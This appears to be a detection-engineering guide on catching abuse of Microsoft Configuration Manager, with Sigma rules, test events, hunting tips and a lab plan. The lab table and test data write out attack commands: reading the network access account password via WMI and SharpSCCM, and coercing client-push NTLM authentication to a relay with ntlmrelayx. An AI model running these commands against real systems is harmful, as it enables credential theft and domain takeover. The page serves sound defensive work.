# Configuration Manager abuse

> Catch stolen network access accounts, relayed client push logons and rogue deployments in Microsoft Configuration Manager (SCCM or MECM).

Source: https://detection.studio/docs/advanced/sccm-abuse

> [!TIP] Page summary
> - Alert when the site server's computer account or the client push account logs on from any address other than the site server, and keep those addresses in a [filter file](https://detection.studio/docs/filtering). The workstation name in the event can't tell you, as a relay copies it.
> - Alert when `CcmExec.exe` or `Ccm32BitLauncher.exe` starts a program from a network share. Application installs run from `ccmcache`.
> - Turn off NTLM fallback and automatic site-wide client push, and replace the network access account with Enhanced HTTP. SpecterOps lists each fix next to the attack it stops.
> - Forward the SMS Provider's audit status messages (30015, 30152, 30226, 40800) to your SIEM, as they record who created a deployment.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Security 4624](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624) | Windows creates a logon session on this computer for a user, computer or service | [Audit](https://detection.studio/docs/sources/windows#audit-policy) "Logon" for success |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy) |
| [PowerShell script blocks, event 4104](https://detection.studio/docs/sources/windows-channels#powershell-4104-script-blocks) | PowerShell first runs a script block, after compiling it, whether typed, scripted or decoded at run time | [Script block logging](https://detection.studio/docs/sources/windows#audit-policy) |

## The campaign

Before you investigate a compromised Configuration Manager account, check what it can do across your estate. Configuration Manager runs code as SYSTEM on every managed host, and its service accounts often have more rights than they need. SpecterOps' Misconfiguration Manager project lists two attacks, `CRED-2` and `ELEVATE-2`, that require only a domain user account.

| ID | Attack | What the attacker gets |
| --- | --- | --- |
| `CRED-2` | Add a computer account, register it as a client and request the `NAAConfig` policy | The network access account (NAA) password, deobfuscated |
| `CRED-3` | Read `CCM_NetworkAccessAccount` from WMI on a client where you're already admin | The same password, decrypted with the SYSTEM DPAPI key |
| `ELEVATE-2` | Send a discovery record naming a relay host, so the site server pushes the client to it | NTLM authentication from the push account and the site server's computer account |
| `EXEC-1`, `EXEC-2` | Deploy an application or script to a collection | Code running as SYSTEM on every member |

Those extra rights explain how a stolen NAA or client push account can turn a phishing foothold into domain compromise. SpecterOps says it commonly finds NAAs that are members of `Full Administrator` and `Domain Admins`, and reports that many organisations give the push account Domain Admin rights for convenience.

The SCCMVNC tool rewrites a client's remote control settings so sessions start without the user's consent. Mandiant's November 2025 report describes its use by UNC1549, an Iran-nexus actor targeting aerospace and defence.

> [!FIELD] Mandiant, 2025
> Mandiant observed UNC1549 using "PowerShell Remoting, Atelier Web Remote Commander ("AWRC"), and SCCM remote control, including execution of variants of SCCMVNC to enable SCCM remote control on systems." The tool "reconfigures the underlying SCCM settings (primarily through WMI interactions)" to disable the consent prompt and connection bar.

## Attack chain

<Flow title="Domain user to SYSTEM on every client" :steps="[
  { label: 'Domain user', kind: 'account', sub: 'adds a computer account' },
  { label: 'Fake client', kind: 'action', sub: 'auto-approved registration', via: 'HTTP', group: 'Management point' },
  { label: 'NAA policy', kind: 'action', sub: 'credentials deobfuscated', group: 'Management point' },
  { label: 'Client push', kind: 'action', sub: 'DDR names relay host', via: 'SharpSCCM', group: 'Site server' },
  { label: 'NTLM relay', kind: 'action', via: 'SMB or HTTP', branches: [
    { label: 'Push account', kind: 'account', sub: 'local admin on clients' },
    { label: 'Site server account', kind: 'account', sub: 'admin on site systems' },
  ] },
  { label: 'Deployment', kind: 'action', sub: 'app or script as SYSTEM', accent: true },
]" />

The relay step is a [coercion](https://detection.studio/docs/deeper/coercion) attack that Configuration Manager starts for you. The deployment step is [remote service execution](https://detection.studio/docs/deeper/remote-services) with a trusted parent process.

## Common rule failures

The obvious rule for a relayed logon compares the workstation name with the site server's name. SpecterOps' DETECT-1 and DETECT-3 tell you to watch the site server's computer account and the push account for logons from other hosts. Try the rule against these events, where `CM01` at 192.0.2.20 is the site server and 203.0.113.50 is the attacker's relay.

```sigma live exercise
title: Site server accounts log on from another workstation
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: 3
    TargetUserName:
      - 'CM01$'
      - 'svc-cmpush'
  filter_site_server:
    WorkstationName: 'CM01'
  condition: selection and not filter_site_server
level: high
```
```json events
[
  {"_expect": true, "_note": "Relayed site server account keeps the name CM01", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "CM01", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": true, "_note": "Relayed client push account", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "-", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server pushes the client to a new laptop", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "CM01", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server reaches the site database with Kerberos", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "-", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "Kerberos"}
]
```

The rule misses the relayed computer account and fires on a Kerberos logon from the site server itself. Before reading on, try to fix both by changing what the rule compares.

## How to fix it

> [!SUCCESS]- Show the answer
> NTLM puts the client's workstation name inside the authentication message, and a relay forwards that message untouched. The DETECT-1 example shows `Workstation Name: SCCM` with the attacker's address in `Source Network Address`. The source IP comes from the TCP connection. Key on `IpAddress`, and keep the site server's addresses in a filter file.

```sigma live focus="7-14"
title: Site server accounts log on from a new address
id: 3f6d2a91-8c47-4b0e-a5d2-7e19c4b86f05
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: 3
    TargetUserName:
      - 'CM01$'
      - 'svc-cmpush'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "Relayed site server account keeps the name CM01", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "CM01", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": true, "_note": "Relayed client push account", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "-", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server pushes the client to a new laptop", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "CM01", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server reaches the site database with Kerberos", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "-", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "Kerberos"},
  {"_expect": false, "_note": "Distribution point role install from the secondary server", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "CM02", "IpAddress": "192.0.2.21", "AuthenticationPackageName": "Kerberos"},
  {"_expect": false, "_note": "The site server connects to its own share", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "-", "IpAddress": "::1", "AuthenticationPackageName": "Kerberos"}
]
```
```yaml filter focus="8-12"
title: Configuration Manager site server addresses
logsource:
  product: windows
  service: security
filter:
  rules:
    - 3f6d2a91-8c47-4b0e-a5d2-7e19c4b86f05 # Site server accounts log on from a new address
  selection:
    IpAddress:
      - '192.0.2.20' # CM01, primary site server
      - '192.0.2.21' # CM02, distribution point
      - '::1' # CM01 connecting to itself
  condition: not selection
```

The rule needs logons from every client. The push account logs on to whichever host the attacker names. Forward 4624 for these two accounts from your workstations as well as your servers, or the relay to a workstation raises no alert. Logons on the site server itself can carry `-` as the address. Exclude those with `Computer` as a second condition.

### Deployments from a share

A deployment child process that starts from `\\` stands out. Application installs run from the client cache in `C:\Windows\ccmcache\`. SpecterOps' EXEC-1 notes that an application can point at any UNC path, including the attacker's own share, and a package deployed with "Run program from distribution point" also starts from a share, so filter those servers by name.

```sigma live focus="6-16"
title: Configuration Manager runs a program from a network share
id: 8b2e4c17-5d9a-4f63-b0e8-2a7c91d4e356
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\CCM\CcmExec.exe'
      - '\CCM\Ccm32BitLauncher.exe'
  selection_unc:
    - Image|startswith: '\\\\'
    - CommandLine|contains: ' \\\\'
    - CommandLine|startswith: '"\\\\'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "Application deployment points at the attacker's share", "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe", "Image": "\\\\files.example.com\\drop\\update.exe", "CommandLine": "\"\\\\files.example.com\\drop\\update.exe\""},
  {"_expect": true, "_note": "Install command wraps a share path in cmd", "ParentImage": "C:\\Windows\\CCM\\Ccm32BitLauncher.exe", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \\\\files.example.com\\drop\\agent.exe"},
  {"_expect": false, "_note": "Normal application install from the client cache", "ParentImage": "C:\\Windows\\CCM\\Ccm32BitLauncher.exe", "Image": "C:\\Windows\\System32\\msiexec.exe", "CommandLine": "msiexec /i \"C:\\Windows\\ccmcache\\3f\\VPNClient.msi\" /qn"},
  {"_expect": false, "_note": "Run Scripts job from the console", "ParentImage": "C:\\Windows\\CCM\\CcmExec.exe", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -NoProfile -ExecutionPolicy Bypass -File \"C:\\Windows\\CCM\\ScriptStore\\5D1F0A.ps1\""}
]
```

Script deployment (EXEC-2) runs a file from the client's script store, so the command line can't tell an admin's script from an attacker's. Catch it in the audit status messages, or with [lineage](https://detection.studio/docs/deeper/lineage) rules on what the script starts.

### Policy secrets on the client

Script block logging records the class name when an attacker reads `CCM_NetworkAccessAccount` from PowerShell. CRED-3 finds it in the `root\ccm\policy\Machine\ActualConfig` namespace.

```sigma live
title: Network access account read from the client
logsource:
  product: windows
  category: ps_script
detection:
  selection:
    ScriptBlockText|contains:
      - 'CCM_NetworkAccessAccount'
      - 'NetworkAccessPassword'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "SpecterOps' check for the NAA in WMI", "EventID": 4104, "ScriptBlockText": "Get-WmiObject -namespace \"root\\ccm\\policy\\Machine\\ActualConfig\" -class \"CCM_NetworkAccessAccount\""},
  {"_expect": false, "_note": "Help desk checks the client version", "EventID": 4104, "ScriptBlockText": "Get-WmiObject -Namespace root\\ccm -Class SMS_Client"}
]
```

SharpSCCM and SharpDPAPI are compiled tools and leave no script block. Treat this rule as a backstop and fix the account itself.

## Hunting tips

- Pull the SMS Provider audit messages from the site database with the `v_StatusMessage` query in DETECT-4, and read every 30226 (deployment created) and 40800 (client operation started) by an account outside your Configuration Manager team.
- Look for event 4741 from an ordinary user shortly before a new client registers. CRED-2 starts with a fresh computer account, and the [machine account rule](https://detection.studio/docs/advanced/delegation-abuse#new-machine-accounts) catches it.
- Watch logons by the NAA to anything other than a distribution point. Clients use it only to fetch content.
- Search the Security log of each SMS Provider host for 4732 events adding members to `SMS Admins` (DETECT-5). A relay to the site database can insert an admin that way.
- Hunt for clients whose remote control settings changed outside a policy refresh, as UNC1549 did with SCCMVNC.

## Lab plan

> [!NOTE] Labs
> Each step in the upcoming Labs runs records telemetry that the rules above should match, or shows where they fall short.

| Step | Tool or command | Telemetry expected | Rule that should fire |
| --- | --- | --- | --- |
| Add a computer account | `addcomputer.py contoso.example.com/labuser -computer-name LAB01$` | 4741 on the domain controller | [Computer account created outside the join accounts](https://detection.studio/docs/advanced/delegation-abuse#new-machine-accounts) |
| Read NAA from WMI | `Get-WmiObject -namespace "root\ccm\policy\Machine\ActualConfig" -class "CCM_NetworkAccessAccount"` | 4104 script block | Network access account read from the client |
| Read NAA with a compiled tool | `SharpSCCM.exe local secrets -m wmi` | 4688 or Sysmon 1, WMI activity | None yet. Record what the WMI-Activity log shows |
| Coerce client push | `SharpSCCM.exe invoke client-push -sms cm01.contoso.example.com -sc PS1 -t 203.0.113.50` with `ntlmrelayx` listening | 4624 for `svc-cmpush` and `CM01$` from 203.0.113.50 on the relay target | Site server accounts log on from a new address |
| Deploy from a share | Application with install path `\\files.example.com\drop\update.exe` deployed to a lab collection | 30152, 30226, 40800 status messages, then a `CcmExec.exe` or `Ccm32BitLauncher.exe` child | Configuration Manager runs a program from a network share |
| Deploy a script | Run Scripts job that writes a file to `C:\Users\Public\` | `powershell.exe` under `CcmExec.exe` from `ScriptStore` | None. Confirm the parent and record the status messages |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Malicious PowerShell Commandlets - ScriptBlock](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_malicious_commandlets.yml) | SigmaHQ/sigma | Offensive cmdlet names in script blocks, including `Invoke-MalSCCM` (test) |
| [Malicious PowerShell Commandlets - ProcessCreation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_malicious_cmdlets.yml) | SigmaHQ/sigma | The same names, `Invoke-MalSCCM` included, on the command line (test) |
| [Potential SMB Relay Attack Tool Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_hktl_relay_attacks_tools.yml) | SigmaHQ/sigma | `ntlmrelayx`, `smbrelayx` and potato tools run on Windows (test) |
| [Add or Remove Computer from DC](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_add_remove_computer.yml) | SigmaHQ/sigma | Events 4741 and 4743, the first step of CRED-2 (test, low) |
| [Msiexec Quiet Installation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_msiexec_install_quiet.yml) | SigmaHQ/sigma | Silent `msiexec` installs, with `Ccm32BitLauncher.exe` as SYSTEM filtered out (test) |

## References

- [SpecterOps: Misconfiguration Manager](https://github.com/subat0mik/Misconfiguration-Manager)
- [SpecterOps: CRED-2, policy request credentials](https://github.com/subat0mik/Misconfiguration-Manager/blob/main/attack-techniques/CRED/CRED-2/cred-2_description.md)
- [SpecterOps: NTLM relay via automatic client push installation](https://github.com/subat0mik/Misconfiguration-Manager/blob/main/attack-techniques/ELEVATE/ELEVATE-2/ELEVATE-2_description.md)
- [SpecterOps: DETECT-1, site server computer account logons from another source](https://github.com/subat0mik/Misconfiguration-Manager/blob/main/defense-techniques/DETECT/DETECT-1/detect-1_description.md)
- [SpecterOps: DETECT-4, application deployment audit status messages](https://github.com/subat0mik/Misconfiguration-Manager/blob/main/defense-techniques/DETECT/DETECT-4/detect-4_description.md)
- [Mandiant: Analysis of UNC1549 TTPs targeting the aerospace and defense sectors](https://cloud.google.com/blog/topics/threat-intelligence/analysis-of-unc1549-ttps-targeting-aerospace-defense)
- [Chris Thompson: Coercing NTLM authentication from SCCM servers](https://posts.specterops.io/coercing-ntlm-authentication-from-sccm-e6e23ea8260a)
- [Adam Chester: Unobfuscating network access accounts](https://blog.xpnsec.com/unobfuscating-network-access-accounts/)
- [ATT&CK T1072: Software Deployment Tools](https://attack.mitre.org/techniques/T1072/)
- [SpecterOps: Lateral Movement without Lateral Movement, CMPivot through ConfigMgr](https://specterops.io/blog/2023/11/07/lateral-movement-without-lateral-movement-brought-to-you-by-configmgr/)
